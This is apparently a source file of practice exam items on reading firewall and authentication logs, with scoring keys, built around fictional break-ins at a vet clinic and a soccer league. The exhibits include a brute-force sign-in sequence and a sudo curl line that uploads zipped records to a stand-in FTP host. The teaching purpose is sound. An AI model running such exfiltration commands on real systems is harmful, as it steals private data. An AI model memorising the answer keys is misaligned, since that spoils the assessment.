// Two practice free responses in the Meeting 44 format: log analysis, 13 points each.
const head = ["Rule", "Action", "Direction", "Protocol", "From", "To", "Port"];

// ================= Practice Free Response 1: Maple Run Veterinary Clinic =================
export const set1 = {
  id: "pfr1-clinic",
  name: "Maple Run Veterinary Clinic's Records Server",
  short: "Maple Run",
  intro: "The exhibits come from the records server of Maple Run Veterinary Clinic. The server is at 203.0.113.40 and holds the clinic's patient records. The clinic manager's front office address is 198.51.100.20.",
  sources: [
    { title: "Exhibit 1: Firewall rules", blocks: [
      { p: "The firewall checks the rules in order, and the first rule that matches a connection decides." },
      { table: { head, rows: [
        ["1", "ALLOW", "in", "TCP", "any", "203.0.113.40", "443"],
        ["2", "ALLOW", "in", "TCP", "any", "203.0.113.40", "3389"],
        ["3", "BLOCK", "in", "any", "any", "any", "any"],
        ["4", "ALLOW", "out", "TCP", "203.0.113.40", "192.0.2.50", "443"],
        ["5", "ALLOW", "out", "TCP", "203.0.113.40", "any", "21"],
        ["6", "BLOCK", "out", "any", "any", "any", "any"],
      ] } },
    ] },
    { blocks: [
      { lead: "Exhibit 2: Network log", pre: [
        "DATE        TIME      RULE  ACTION  PROTO  SOURCE          SPORT  DESTINATION     DPORT",
        "2026-11-23  17:41:08  2     ALLOW   TCP    198.51.100.20   61004  203.0.113.40    3389",
        "2026-11-23  18:15:40  1     ALLOW   TCP    192.0.2.133     40318  203.0.113.40    443",
        "2026-11-24  02:00:03  5     ALLOW   TCP    203.0.113.40    49511  192.0.2.60      21",
        "2026-11-24  02:00:41  4     ALLOW   TCP    203.0.113.40    49520  192.0.2.50      443",
        "2026-11-24  02:05:50  3     BLOCK   TCP    192.0.2.201     33017  203.0.113.40    445",
        "2026-11-24  02:09:15  3     BLOCK   TCP    203.0.113.58    49871  203.0.113.40    22",
        "2026-11-24  02:11:38  2     ALLOW   TCP    203.0.113.58    50112  203.0.113.40    3389",
        "2026-11-24  02:11:41  2     ALLOW   TCP    203.0.113.58    50118  203.0.113.40    3389",
        "2026-11-24  02:11:45  2     ALLOW   TCP    203.0.113.58    50121  203.0.113.40    3389",
        "2026-11-24  02:11:49  2     ALLOW   TCP    203.0.113.58    50127  203.0.113.40    3389",
        "2026-11-24  02:11:53  2     ALLOW   TCP    203.0.113.58    50130  203.0.113.40    3389",
        "2026-11-24  02:11:58  2     ALLOW   TCP    203.0.113.58    50136  203.0.113.40    3389",
        "2026-11-24  02:12:04  2     ALLOW   TCP    203.0.113.58    50141  203.0.113.40    3389",
        "2026-11-24  02:19:52  5     ALLOW   TCP    203.0.113.40    52004  203.0.113.99    21",
      ].join("\n") },
      { lead: "Exhibit 3: Authentication log", pre: [
        "Nov 23 17:41:09 xrdp-sesman: ACCEPTED password for clinicmgr from 198.51.100.20 port 61004",
        "Nov 24 02:11:38 xrdp-sesman: FAILED password for administrator from 203.0.113.58 port 50112",
        "Nov 24 02:11:41 xrdp-sesman: FAILED password for administrator from 203.0.113.58 port 50118",
        "Nov 24 02:11:45 xrdp-sesman: FAILED password for admin from 203.0.113.58 port 50121",
        "Nov 24 02:11:49 xrdp-sesman: FAILED password for clinicmgr from 203.0.113.58 port 50127",
        "Nov 24 02:11:53 xrdp-sesman: FAILED password for clinicmgr from 203.0.113.58 port 50130",
        "Nov 24 02:11:58 xrdp-sesman: FAILED password for clinicmgr from 203.0.113.58 port 50136",
        "Nov 24 02:12:04 xrdp-sesman: ACCEPTED password for clinicmgr from 203.0.113.58 port 50141",
        "Nov 24 02:15:26 sudo: clinicmgr : TTY=pts/1 ; USER=root ; COMMAND=/usr/bin/zip -r /tmp/charts.zip /srv/records",
        "Nov 24 02:19:50 sudo: clinicmgr : TTY=pts/1 ; USER=root ; COMMAND=/usr/bin/curl -T /tmp/charts.zip ftp://203.0.113.99/",
      ].join("\n") },
    ] },
    { title: "Exhibit 4: Records server policy", blocks: [
      { ul: [
        "Only the clinic manager may manage the server from a distance, and only from the front office address, 198.51.100.20, on port 3389, between 7:30 a.m. and 6:00 p.m.",
        "Every account must have a password of at least 10 characters, changed every 6 months.",
        "Patient records may leave the server only for the nightly backup to 192.0.2.60 on port 21 and to the clinic's lab, 192.0.2.50, on port 443.",
        "The clinic's online portal, on port 443, is open to anyone.",
      ] },
    ] },
  ],
};

const it1 = [
  {
    id: "pfr1-a1", skill: "firewalls", type: "fr", set: "pfr1-clinic", part: "A", sub: "i", scale: 1,
    lead: "Consider the firewall rules (Exhibit 1), the network log (Exhibit 2), and the server policy (Exhibit 4).",
    prompt: "Identify the rule that let the address 203.0.113.58 reach port 3389, and name one time in the network log that shows the rule letting it in.",
    earns: "Names rule 2 and a time from the network log when 203.0.113.58 reached port 3389.",
    yes: [
      "Rule 2, which allows TCP from any address to port 3389, and the line at 02:11:38 (or any line from 02:11:38 to 02:12:04) where 203.0.113.58 is ALLOWed by rule 2.",
    ],
    no: [
      "Name rule 1 (port 443) or rule 3 (the block rule).",
      "Name rule 2 with no time or address from the log.",
      "Name a time when 203.0.113.58 was blocked, such as 02:09:15.",
    ],
    example: "Rule 2. It allows TCP from any address to 203.0.113.40 on port 3389, and the log line at 02:11:38 shows 203.0.113.58 allowed by rule 2 to port 3389.",
    notExample: "A rule let the address in.",
  },
  {
    id: "pfr1-a2", skill: "firewalls", type: "fr", set: "pfr1-clinic", part: "A", sub: "ii", scale: 1,
    lead: "Consider the firewall rules (Exhibit 1), the network log (Exhibit 2), and the server policy (Exhibit 4).",
    prompt: "Explain why the rule from part A (i) breaks the server policy.",
    earns: "Explains that the policy allows port 3389 only from 198.51.100.20, but the rule allows any address.",
    yes: [
      "The first policy line lets the clinic manager manage the server only from 198.51.100.20, but rule 2 says From any, so 203.0.113.58 was allowed in when it is not that address.",
      "Rule 2 opens port 3389 to the whole internet, and the policy allows port 3389 from one address, the front office at 198.51.100.20.",
    ],
    no: [
      "Say rule 2 is bad with no policy line or address.",
      "Say port 3389 should be closed (the policy allows it from one address).",
      "Quote the password rule in the second policy line.",
    ],
    example: "The first policy line says the server may be managed only from the front office address, 198.51.100.20. Rule 2 allows port 3389 from any address, so 203.0.113.58 could reach it at 02:11:38, and it is not the front office.",
    notExample: "Rule 2 is not secure.",
  },
  {
    id: "pfr1-b1", skill: "firewalls", type: "fr", set: "pfr1-clinic", part: "B", sub: "i", scale: 1,
    lead: "The rule from part A (i) needs to change so that it follows the policy.",
    prompt: "Rewrite the rule so that it follows the policy. Give all seven columns: rule, action, direction, protocol, from, to, and port.",
    earns: "Rewrites rule 2 with every column correct: from 198.51.100.20 only.",
    yes: [
      "Rule 2, ALLOW, in, TCP, from 198.51.100.20, to 203.0.113.40, port 3389. (The rule can be in a table or in words as long as every column is right.)",
    ],
    no: [
      "Leave From as any.",
      "Change the action to BLOCK, which would stop the clinic manager too.",
      "Give a rule with a missing column, or a different port.",
    ],
    example: "Rule 2, ALLOW, in, TCP, from 198.51.100.20, to 203.0.113.40, port 3389.",
    notExample: "Only allow the office.",
  },
  {
    id: "pfr1-c1", skill: "net-logs", type: "fr", set: "pfr1-clinic", part: "C", sub: "i", scale: 1,
    lead: "Some connections in the network log (Exhibit 2) were blocked.",
    prompt: "Identify one blocked connection by its time and source address, and name the rule that blocked it.",
    earns: "Identifies one BLOCK line by time and address and names rule 3.",
    yes: [
      "The line at 02:09:15 from 203.0.113.58, blocked by rule 3.",
      "The line at 02:05:50 from 192.0.2.201, blocked by rule 3.",
    ],
    no: [
      "Name an ALLOW line, such as 02:11:38.",
      "Give the time or address without the rule number.",
      "Name a rule other than rule 3.",
    ],
    example: "At 02:09:15, the connection from 203.0.113.58 was blocked by rule 3.",
    notExample: "Some connection was blocked.",
  },
  {
    id: "pfr1-c2", skill: "net-logs", type: "fr", set: "pfr1-clinic", part: "C", sub: "ii", scale: 1,
    lead: "Some connections in the network log (Exhibit 2) were blocked.",
    prompt: "For the connection you chose in part C (i), name the port it tried to reach and the service that uses that port. Explain why no earlier rule let it through.",
    earns: "Names the port and its service, and says rules 1 and 2 allow only ports 443 and 3389.",
    yes: [
      "Port 22, which is SSH. Rule 1 allows only port 443 and rule 2 allows only port 3389, so rule 3 was the first rule to match.",
      "Port 445, which is SMB file sharing. Rules 1 and 2 are for ports 443 and 3389 only, so rule 3, block in any, matched first.",
    ],
    no: [
      "Name the port without its service, or give a port that does not match the line you chose.",
      "Say the connection was blocked with no reason from the rules.",
    ],
    example: "It tried to reach port 22, which is SSH. Rule 1 allows only port 443 and rule 2 allows only port 3389, so nothing allowed port 22 before rule 3 blocked it.",
    notExample: "It was blocked because it was bad.",
  },
  {
    id: "pfr1-d1", skill: "fr-log", type: "fr", set: "pfr1-clinic", part: "D", sub: "i", scale: 1,
    lead: "Use both logs (Exhibits 2 and 3) to follow the address 203.0.113.58.",
    prompt: "Describe what the address did from 02:09:15 until it was signed in. Give the times in order.",
    earns: "Describes the blocked port 22 attempt, the connections to port 3389, the failed passwords, and the sign-in at 02:12:04, with times in order.",
    yes: [
      "At 02:09:15 it tried port 22 and rule 3 blocked it. From 02:11:38 it connected to port 3389, which rule 2 allowed, and failed six passwords (administrator, admin, and clinicmgr) in about 20 seconds. At 02:12:04 it was ACCEPTED as clinicmgr.",
    ],
    no: [
      "Give events with no times, or out of order.",
      "Describe only the log lines in one exhibit.",
      "Stop before the accepted sign-in at 02:12:04.",
    ],
    example: "At 02:09:15 203.0.113.58 tried port 22 and was blocked by rule 3. At 02:11:38 it reached port 3389 through rule 2 and failed six passwords for administrator, admin, and clinicmgr by 02:11:58. At 02:12:04 the sign-in for clinicmgr was ACCEPTED from port 50141.",
    notExample: "It tried to get in and got in.",
  },
  {
    id: "pfr1-d2", skill: "fr-log", type: "fr", set: "pfr1-clinic", part: "D", sub: "ii", scale: 1,
    lead: "Use both logs (Exhibits 2 and 3) to follow the address 203.0.113.58.",
    prompt: "Describe what happened on the server after the sign-in at 02:12:04. Give the times in order.",
    earns: "Describes the zip of /srv/records at 02:15:26, the curl at 02:19:50, and the outbound line at 02:19:52, in order.",
    yes: [
      "At 02:15:26 the account ran sudo as root to zip /srv/records into /tmp/charts.zip. At 02:19:50 it ran curl as root to send the zip to 203.0.113.99 by FTP, and at 02:19:52 the network log shows the server connecting to 203.0.113.99 on port 21, allowed by rule 5.",
    ],
    no: [
      "Describe the guessing again.",
      "Name the commands with no times.",
      "Leave out the outbound connection in the network log.",
    ],
    example: "At 02:15:26 clinicmgr used sudo to zip /srv/records into /tmp/charts.zip as root. At 02:19:50 it used curl to send the zip to ftp://203.0.113.99/, and at 02:19:52 the network log shows the server connecting to 203.0.113.99 on port 21, allowed by rule 5.",
    notExample: "It stole files.",
  },
  {
    id: "pfr1-e1", skill: "fr-log", type: "fr", set: "pfr1-clinic", part: "E", sub: "i", scale: 1,
    lead: "An indicator of compromise is a sign in the logs that an attack happened.",
    prompt: "Identify one indicator of compromise in the authentication log (Exhibit 3), and name the evidence.",
    earns: "Identifies one indicator in Exhibit 3 and names evidence (a time, an address, or a command).",
    yes: [
      "Six failed passwords from 203.0.113.58 between 02:11:38 and 02:11:58, too fast for a person typing.",
      "An ACCEPTED sign-in for clinicmgr at 02:12:04 from 203.0.113.58, which is not 198.51.100.20, and at night, outside 7:30 a.m. to 6:00 p.m.",
      "The sudo line at 02:15:26 that zips /srv/records, or the sudo line at 02:19:50 that sends the zip to 203.0.113.99.",
    ],
    no: [
      "Name an indicator from the network log.",
      "Name the 17:41:09 sign-in from 198.51.100.20 (that is the clinic manager).",
      "Say the log looks strange with no line or time.",
    ],
    example: "Six FAILED passwords from 203.0.113.58 between 02:11:38 and 02:11:58, about one every four seconds, followed by an ACCEPTED sign-in at 02:12:04.",
    notExample: "Something strange is in the log.",
  },
  {
    id: "pfr1-e2", skill: "fr-log", type: "fr", set: "pfr1-clinic", part: "E", sub: "ii", scale: 1,
    lead: "An indicator of compromise is a sign in the logs that an attack happened.",
    prompt: "Identify one indicator of compromise in the network log (Exhibit 2), and name the evidence.",
    earns: "Identifies one indicator in Exhibit 2 and names evidence (a time, an address, or a port).",
    yes: [
      "The outbound line at 02:19:52 from the server to 203.0.113.99 on port 21, an address that is not the backup or the lab.",
      "Seven connections from 203.0.113.58 to port 3389 in 26 seconds, from 02:11:38 to 02:12:04.",
      "The blocked probe of port 22 from 203.0.113.58 at 02:09:15, minutes before the same address reached port 3389.",
    ],
    no: [
      "Name an indicator from the authentication log.",
      "Name the 02:00:03 line to 192.0.2.60 (that is the nightly backup).",
      "Say there is a lot of traffic with no time or address.",
    ],
    example: "At 02:19:52 the server made an outbound connection to 203.0.113.99 on port 21. That address is not the backup address or the lab address, so records may have left the server.",
    notExample: "A lot of traffic.",
  },
  {
    id: "pfr1-f1", skill: "net-logs", type: "fr", set: "pfr1-clinic", part: "F", sub: "i", scale: 1,
    lead: "Consider the outbound line at 02:19:52 in the network log (Exhibit 2) and the server policy (Exhibit 4).",
    prompt: "Explain which line of the policy this outbound connection breaks, and how.",
    earns: "Names the policy line about records leaving the server and says the destination is not 192.0.2.60 on port 21 or 192.0.2.50 on port 443.",
    yes: [
      "The third policy line: records may leave only to 192.0.2.60 on port 21 or 192.0.2.50 on port 443. The line at 02:19:52 goes to 203.0.113.99, which is neither.",
    ],
    no: [
      "Name the first or second policy line.",
      "Say it breaks the policy with no destination address.",
    ],
    example: "It breaks the third line, which lets records leave only for the nightly backup to 192.0.2.60 and the lab at 192.0.2.50. At 02:19:52 the server connected to 203.0.113.99, which is neither of them.",
    notExample: "It breaks a policy rule.",
  },
  {
    id: "pfr1-f2", skill: "net-logs", type: "fr", set: "pfr1-clinic", part: "F", sub: "ii", scale: 1,
    lead: "Consider the outbound line at 02:19:52 in the network log (Exhibit 2) and the server policy (Exhibit 4).",
    prompt: "State what was most likely sent, and give the evidence from the authentication log (Exhibit 3).",
    earns: "Says patient records, with the zip of /srv/records at 02:15:26 or the curl at 02:19:50 as evidence.",
    yes: [
      "The clinic's patient records, zipped as /tmp/charts.zip from /srv/records at 02:15:26 and sent by curl at 02:19:50.",
    ],
    no: [
      "Say data with no kind of data and no evidence.",
      "Name the passwords that were guessed.",
    ],
    example: "The patient records. At 02:15:26 sudo zipped /srv/records into /tmp/charts.zip, and at 02:19:50 curl sent that file to 203.0.113.99, two seconds before the log line at 02:19:52.",
    notExample: "Some files.",
  },
  {
    id: "pfr1-g1", skill: "firewalls", type: "fr", set: "pfr1-clinic", part: "G", sub: "i", scale: 1,
    lead: "The clinic still needs the nightly backup to 192.0.2.60 and the lab connection to 192.0.2.50.",
    prompt: "Write one outbound rule change that would have stopped this transfer without stopping the backup or the lab. Give all seven columns.",
    earns: "Changes rule 5 to ALLOW out TCP from 203.0.113.40 to 192.0.2.60 on port 21, or an equal change with every column right.",
    yes: [
      "Rule 5, ALLOW, out, TCP, from 203.0.113.40, to 192.0.2.60, port 21. Then rule 6 blocks the line to 203.0.113.99.",
      "A BLOCK, out, TCP, from 203.0.113.40, to any, port 21 rule placed after the backup rule, with the backup rule allowing only 192.0.2.60.",
    ],
    no: [
      "Block all outbound traffic, which stops the backup and the lab.",
      "Leave To as any on port 21.",
      "Write an inbound rule.",
    ],
    example: "Rule 5, ALLOW, out, TCP, from 203.0.113.40, to 192.0.2.60, port 21. The backup still works, and the connection to 203.0.113.99 at 02:19:52 would have reached rule 6 and been blocked.",
    notExample: "Block FTP.",
  },
  {
    id: "pfr1-h1", skill: "controls", type: "fr", set: "pfr1-clinic", part: "H", sub: "i", scale: 1,
    lead: "The sign-in for clinicmgr was ACCEPTED at 02:12:04 after six failed passwords.",
    prompt: "Name one control, other than the rule you wrote in part B, that would have stopped the sign-in. Classify it by function (preventive, detective, corrective, deterrent, or compensating) and give a reason.",
    earns: "Names a control that would have stopped the sign-in and gives its function correctly with a reason.",
    yes: [
      "An account lockout after a few failed passwords: preventive, because the account locks before the seventh guess at 02:12:04.",
      "An IPS that drops an address after repeated failed sign-ins: preventive, because it blocks 203.0.113.58 before the right password is found.",
      "Multifactor authentication or a VPN for remote access: preventive, because a guessed password alone would not get in.",
    ],
    no: [
      "Name a control with no function, or the wrong function (an alert that only reports the guessing is detective and would not have stopped it).",
      "Name a longer password with no way it would stop the sign-in.",
      "Repeat the rule from part B.",
    ],
    example: "An account lockout after five failed passwords. It is preventive, because it would lock clinicmgr after the fifth failure at 02:11:53, so the right password at 02:12:04 would not have been accepted.",
    notExample: "Preventive.",
  },
];

// ================= Practice Free Response 2: Riverbend Youth Soccer League =================
export const set2 = {
  id: "pfr2-league",
  name: "Riverbend Youth Soccer League's Registration Server",
  short: "Riverbend",
  intro: "The exhibits come from the registration web server of Riverbend Youth Soccer League. The server is at 203.0.113.80 and holds each player's name, birth date, and a parent's phone number. The league office address is 198.51.100.40.",
  sources: [
    { title: "Exhibit 1: Firewall rules", blocks: [
      { p: "The firewall checks the rules in order, and the first rule that matches a connection decides." },
      { table: { head, rows: [
        ["1", "ALLOW", "in", "TCP", "any", "203.0.113.80", "443"],
        ["2", "ALLOW", "in", "TCP", "any", "203.0.113.80", "80"],
        ["3", "ALLOW", "in", "TCP", "198.51.100.40", "203.0.113.80", "3306"],
        ["4", "BLOCK", "in", "any", "any", "any", "any"],
        ["5", "ALLOW", "out", "TCP", "203.0.113.80", "any", "25"],
        ["6", "ALLOW", "out", "UDP", "203.0.113.80", "192.0.2.53", "53"],
        ["7", "BLOCK", "out", "any", "any", "any", "any"],
      ] } },
    ] },
    { blocks: [
      { lead: "Exhibit 2: Network log", pre: [
        "DATE        TIME      RULE  ACTION  PROTO  SOURCE          SPORT  DESTINATION     DPORT",
        "2026-11-30  18:30:07  1     ALLOW   TCP    198.51.100.40   52210  203.0.113.80    443",
        "2026-11-30  19:04:52  1     ALLOW   TCP    192.0.2.77      38010  203.0.113.80    443",
        "2026-12-01  03:00:02  6     ALLOW   UDP    203.0.113.80    40111  192.0.2.53      53",
        "2026-12-01  03:00:30  5     ALLOW   TCP    203.0.113.80    44120  192.0.2.25      25",
        "2026-12-01  03:02:10  4     BLOCK   TCP    203.0.113.114   49802  203.0.113.80    3306",
        "2026-12-01  03:03:55  4     BLOCK   TCP    192.0.2.140     33001  203.0.113.80    23",
        "2026-12-01  03:05:21  2     ALLOW   TCP    203.0.113.114   40122  203.0.113.80    80",
        "2026-12-01  03:05:24  2     ALLOW   TCP    203.0.113.114   40125  203.0.113.80    80",
        "2026-12-01  03:05:28  2     ALLOW   TCP    203.0.113.114   40129  203.0.113.80    80",
        "2026-12-01  03:05:32  2     ALLOW   TCP    203.0.113.114   40133  203.0.113.80    80",
        "2026-12-01  03:05:35  2     ALLOW   TCP    203.0.113.114   40136  203.0.113.80    80",
        "2026-12-01  03:05:39  2     ALLOW   TCP    203.0.113.114   40140  203.0.113.80    80",
        "2026-12-01  03:05:44  2     ALLOW   TCP    203.0.113.114   40144  203.0.113.80    80",
        "2026-12-01  03:07:02  2     ALLOW   TCP    203.0.113.114   40152  203.0.113.80    80",
        "2026-12-01  03:09:40  5     ALLOW   TCP    203.0.113.80    44871  203.0.113.200   25",
      ].join("\n") },
      { lead: "Exhibit 3: Registration site sign-in log", pre: [
        "Nov 30 18:30:08 regapp: LOGIN OK for registrar from 198.51.100.40 port 52210",
        "Dec 01 03:05:21 regapp: LOGIN FAILED for lgadmin from 203.0.113.114 port 40122",
        "Dec 01 03:05:24 regapp: LOGIN FAILED for lgadmin from 203.0.113.114 port 40125",
        "Dec 01 03:05:28 regapp: LOGIN FAILED for lgadmin from 203.0.113.114 port 40129",
        "Dec 01 03:05:32 regapp: LOGIN FAILED for lgadmin from 203.0.113.114 port 40133",
        "Dec 01 03:05:35 regapp: LOGIN FAILED for lgadmin from 203.0.113.114 port 40136",
        "Dec 01 03:05:39 regapp: LOGIN FAILED for lgadmin from 203.0.113.114 port 40140",
        "Dec 01 03:05:44 regapp: LOGIN OK for lgadmin from 203.0.113.114 port 40144",
        "Dec 01 03:07:09 regapp: lgadmin ran DATABASE BACKUP to /tmp/registrations.sql",
        "Dec 01 03:09:38 regapp: lgadmin sent mail with attachment /tmp/registrations.sql",
      ].join("\n") },
    ] },
    { title: "Exhibit 4: Registration server policy", blocks: [
      { ul: [
        "The registration site, including its sign-in page, is reached only over HTTPS on port 443. Port 80 stays closed.",
        "Only the registrar and the league manager have admin accounts. Admin pages are used only from 9:00 a.m. to 5:00 p.m., and every admin password has at least 12 characters.",
        "The database port, 3306, is used only by the league office, 198.51.100.40.",
        "The server sends email only through the league's mail service, 192.0.2.25, on port 25. Player information may not be sent to any other address.",
      ] },
    ] },
  ],
};

const it2 = [
  {
    id: "pfr2-a1", skill: "firewalls", type: "fr", set: "pfr2-league", part: "A", sub: "i", scale: 1,
    lead: "Consider the firewall rules (Exhibit 1), the network log (Exhibit 2), and the server policy (Exhibit 4).",
    prompt: "Identify the rule that let the address 203.0.113.114 reach the registration site on port 80, and name one time in the network log that shows the rule letting it in.",
    earns: "Names rule 2 and a time from the network log when 203.0.113.114 reached port 80.",
    yes: [
      "Rule 2, which allows TCP from any address to port 80, and the line at 03:05:21 (or any line from 03:05:21 to 03:07:02) where 203.0.113.114 is ALLOWed by rule 2.",
    ],
    no: [
      "Name rule 1 (port 443) or rule 4 (the block rule).",
      "Name rule 2 with no time or address from the log.",
      "Name the blocked line at 03:02:10.",
    ],
    example: "Rule 2. It allows TCP from any address to 203.0.113.80 on port 80, and the line at 03:05:21 shows 203.0.113.114 allowed by rule 2.",
    notExample: "A rule let the address in.",
  },
  {
    id: "pfr2-a2", skill: "firewalls", type: "fr", set: "pfr2-league", part: "A", sub: "ii", scale: 1,
    lead: "Consider the firewall rules (Exhibit 1), the network log (Exhibit 2), and the server policy (Exhibit 4).",
    prompt: "Explain why the rule from part A (i) breaks the server policy.",
    earns: "Explains that the first policy line allows the site only over HTTPS on port 443 and keeps port 80 closed.",
    yes: [
      "The first policy line says the site, including its sign-in page, is reached only on port 443 and port 80 stays closed, but rule 2 allows port 80 from any address, so the guesses at 03:05:21 reached the sign-in page over port 80.",
    ],
    no: [
      "Say rule 2 is bad with no policy line or port.",
      "Say port 443 should be closed.",
      "Quote the database port line.",
    ],
    example: "The first policy line says the registration site is reached only over HTTPS on port 443 and that port 80 stays closed. Rule 2 allows port 80 from any address, so 203.0.113.114 reached the sign-in page on port 80 at 03:05:21.",
    notExample: "Rule 2 is not secure.",
  },
  {
    id: "pfr2-b1", skill: "firewalls", type: "fr", set: "pfr2-league", part: "B", sub: "i", scale: 1,
    lead: "The rule from part A (i) needs to change so that it follows the policy.",
    prompt: "Rewrite the rule so that it follows the policy. Give all seven columns: rule, action, direction, protocol, from, to, and port.",
    earns: "Rewrites rule 2 as BLOCK in TCP any to 203.0.113.80 port 80, with every column correct.",
    yes: [
      "Rule 2, BLOCK, in, TCP, from any, to 203.0.113.80, port 80. (The rule can be in a table or in words as long as every column is right.)",
    ],
    no: [
      "Leave the action as ALLOW.",
      "Block port 443, which the policy requires.",
      "Give a rule with a missing column, or a different port.",
    ],
    example: "Rule 2, BLOCK, in, TCP, from any, to 203.0.113.80, port 80.",
    notExample: "Close the port.",
  },
  {
    id: "pfr2-c1", skill: "net-logs", type: "fr", set: "pfr2-league", part: "C", sub: "i", scale: 1,
    lead: "Some connections in the network log (Exhibit 2) were blocked.",
    prompt: "Identify one blocked connection by its time and source address, and name the rule that blocked it.",
    earns: "Identifies one BLOCK line by time and address and names rule 4.",
    yes: [
      "The line at 03:02:10 from 203.0.113.114, blocked by rule 4.",
      "The line at 03:03:55 from 192.0.2.140, blocked by rule 4.",
    ],
    no: [
      "Name an ALLOW line, such as 03:05:21.",
      "Give the time or address without the rule number.",
      "Name a rule other than rule 4.",
    ],
    example: "At 03:02:10, the connection from 203.0.113.114 was blocked by rule 4.",
    notExample: "Some connection was blocked.",
  },
  {
    id: "pfr2-c2", skill: "net-logs", type: "fr", set: "pfr2-league", part: "C", sub: "ii", scale: 1,
    lead: "Some connections in the network log (Exhibit 2) were blocked.",
    prompt: "For the connection you chose in part C (i), name the port it tried to reach and the service that uses that port. Explain why no earlier rule let it through.",
    earns: "Names the port and its service, and says why rules 1 to 3 did not match.",
    yes: [
      "Port 3306, which is MySQL, the database. Rule 3 allows port 3306 only from 198.51.100.40, and 203.0.113.114 is a different address, and rules 1 and 2 are for ports 443 and 80, so rule 4 matched first.",
      "Port 23, which is Telnet. Rules 1 and 2 allow only ports 443 and 80, and rule 3 is for port 3306 from the league office, so rule 4 blocked it.",
    ],
    no: [
      "Name the port without its service, or give a port that does not match the line you chose.",
      "Say the connection was blocked with no reason from the rules.",
    ],
    example: "It tried to reach port 3306, which is MySQL. Rule 3 allows 3306 only from 198.51.100.40, and 203.0.113.114 is not that address, so rule 4 was the first rule to match.",
    notExample: "It was blocked because it was bad.",
  },
  {
    id: "pfr2-d1", skill: "fr-log", type: "fr", set: "pfr2-league", part: "D", sub: "i", scale: 1,
    lead: "Use both logs (Exhibits 2 and 3) to follow the address 203.0.113.114.",
    prompt: "Describe what the address did from 03:02:10 until it was signed in. Give the times in order.",
    earns: "Describes the blocked port 3306 attempt, the connections to port 80, the six failed sign-ins for lgadmin, and the sign-in at 03:05:44, with times in order.",
    yes: [
      "At 03:02:10 it tried port 3306 and rule 4 blocked it. From 03:05:21 it connected to port 80, which rule 2 allowed, and failed six sign-ins for lgadmin in 18 seconds. At 03:05:44 the sign-in for lgadmin was OK.",
    ],
    no: [
      "Give events with no times, or out of order.",
      "Describe only the log lines in one exhibit.",
      "Stop before the OK sign-in at 03:05:44.",
    ],
    example: "At 03:02:10 203.0.113.114 tried port 3306 and rule 4 blocked it. At 03:05:21 it reached port 80 through rule 2 and failed six sign-ins for lgadmin by 03:05:39. At 03:05:44 the sign-in for lgadmin was OK from port 40144.",
    notExample: "It tried to get in and got in.",
  },
  {
    id: "pfr2-d2", skill: "fr-log", type: "fr", set: "pfr2-league", part: "D", sub: "ii", scale: 1,
    lead: "Use both logs (Exhibits 2 and 3) to follow the address 203.0.113.114.",
    prompt: "Describe what happened on the server after the sign-in at 03:05:44. Give the times in order.",
    earns: "Describes the database backup at 03:07:09, the mail at 03:09:38, and the outbound line at 03:09:40, in order.",
    yes: [
      "At 03:07:09 lgadmin ran a DATABASE BACKUP to /tmp/registrations.sql. At 03:09:38 lgadmin sent mail with that file attached, and at 03:09:40 the network log shows the server connecting to 203.0.113.200 on port 25, allowed by rule 5.",
    ],
    no: [
      "Describe the guessing again.",
      "Name the backup and the mail with no times.",
      "Leave out the outbound connection in the network log.",
    ],
    example: "At 03:07:09 lgadmin made a database backup in /tmp/registrations.sql. At 03:09:38 lgadmin sent mail with that file attached, and at 03:09:40 the server connected to 203.0.113.200 on port 25, which rule 5 allowed.",
    notExample: "It stole the database.",
  },
  {
    id: "pfr2-e1", skill: "fr-log", type: "fr", set: "pfr2-league", part: "E", sub: "i", scale: 1,
    lead: "An indicator of compromise is a sign in the logs that an attack happened.",
    prompt: "Identify one indicator of compromise in the sign-in log (Exhibit 3), and name the evidence.",
    earns: "Identifies one indicator in Exhibit 3 and names evidence (a time, an address, or an action).",
    yes: [
      "Six LOGIN FAILED lines for lgadmin from 203.0.113.114 between 03:05:21 and 03:05:39, then LOGIN OK at 03:05:44.",
      "A LOGIN OK for lgadmin at 03:05:44, at night, outside 9:00 a.m. to 5:00 p.m., from an address that is not the league office.",
      "The DATABASE BACKUP at 03:07:09, or the mail with /tmp/registrations.sql attached at 03:09:38.",
    ],
    no: [
      "Name an indicator from the network log.",
      "Name the 18:30:08 sign-in from 198.51.100.40 (that is the registrar).",
      "Say the log looks strange with no line or time.",
    ],
    example: "Six LOGIN FAILED lines for lgadmin from 203.0.113.114 between 03:05:21 and 03:05:39, about one every three seconds, followed by LOGIN OK at 03:05:44.",
    notExample: "Something strange is in the log.",
  },
  {
    id: "pfr2-e2", skill: "fr-log", type: "fr", set: "pfr2-league", part: "E", sub: "ii", scale: 1,
    lead: "An indicator of compromise is a sign in the logs that an attack happened.",
    prompt: "Identify one indicator of compromise in the network log (Exhibit 2), and name the evidence.",
    earns: "Identifies one indicator in Exhibit 2 and names evidence (a time, an address, or a port).",
    yes: [
      "The outbound line at 03:09:40 from the server to 203.0.113.200 on port 25, an address that is not the mail service at 192.0.2.25.",
      "Seven connections from 203.0.113.114 to port 80 in 23 seconds, from 03:05:21 to 03:05:44.",
      "The blocked try for port 3306 from 203.0.113.114 at 03:02:10, minutes before the same address reached port 80.",
    ],
    no: [
      "Name an indicator from the sign-in log.",
      "Name the 03:00:30 line to 192.0.2.25 (that is the league's mail service).",
      "Say there is a lot of traffic with no time or address.",
    ],
    example: "At 03:09:40 the server made an outbound connection to 203.0.113.200 on port 25. That address is not the league's mail service at 192.0.2.25, so player information may have left the server.",
    notExample: "A lot of traffic.",
  },
  {
    id: "pfr2-f1", skill: "net-logs", type: "fr", set: "pfr2-league", part: "F", sub: "i", scale: 1,
    lead: "Consider the outbound line at 03:09:40 in the network log (Exhibit 2) and the server policy (Exhibit 4).",
    prompt: "Explain which line of the policy this outbound connection breaks, and how.",
    earns: "Names the policy line about email and says the destination is not 192.0.2.25.",
    yes: [
      "The fourth policy line: the server may send email only through the mail service, 192.0.2.25, and player information may not go to any other address. The line at 03:09:40 goes to 203.0.113.200.",
    ],
    no: [
      "Name the first, second, or third policy line.",
      "Say it breaks the policy with no destination address.",
    ],
    example: "It breaks the fourth line, which lets the server send email only through 192.0.2.25. At 03:09:40 the server connected to 203.0.113.200 on port 25, which is a different address.",
    notExample: "It breaks a policy rule.",
  },
  {
    id: "pfr2-f2", skill: "net-logs", type: "fr", set: "pfr2-league", part: "F", sub: "ii", scale: 1,
    lead: "Consider the outbound line at 03:09:40 in the network log (Exhibit 2) and the server policy (Exhibit 4).",
    prompt: "State what was most likely sent, and give the evidence from the sign-in log (Exhibit 3).",
